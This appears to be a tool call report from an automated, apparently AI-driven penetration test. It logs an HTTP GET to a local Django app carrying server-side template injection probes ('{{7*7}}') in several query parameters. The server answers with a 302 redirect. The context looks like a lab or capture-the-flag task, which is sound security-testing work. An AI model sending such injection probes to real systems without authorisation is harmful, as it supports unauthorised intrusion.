# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-9
- **Identifier**: home_search_ssti_probe
- **Call ID**: 3IxEQcwBobnlAXHpzcPw1pJdicQ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: sessionid=obs5tg3r782juadg33gci5hosl3t0f77'
https: auto
method: GET
query-params: q={{7*7}}&search={{7*7}}&name={{7*7}}&greeting={{7*7}}
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32831/accounts/home/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32831/accounts/home/)
[info] request packet (331 bytes):
GET /accounts/home/?q=%7B%7B7%2A7%7D%7D&search=%7B%7B7%2A7%7D%7D&name=%7B%7B7%2A7%7D%7D&greeting=%7B%7B7%2A7%7D%7D HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: sessionid=obs5tg3r782juadg33gci5hosl3t0f77


[info] remote 127.0.0.1:32831 is open
[info] dns: 346ns, connect: 489.86µs, server: 3.562459ms, total: 4.636603ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:331] saved to /home/djx/yakit-projects/temp/http-request-2807239496.txt
[info] response packet [size:296] saved to /home/djx/yakit-projects/temp/http-response-3469221952.txt
[info] response packet (296 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 12:30:04 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 0


``````````

## STDERR

(empty)
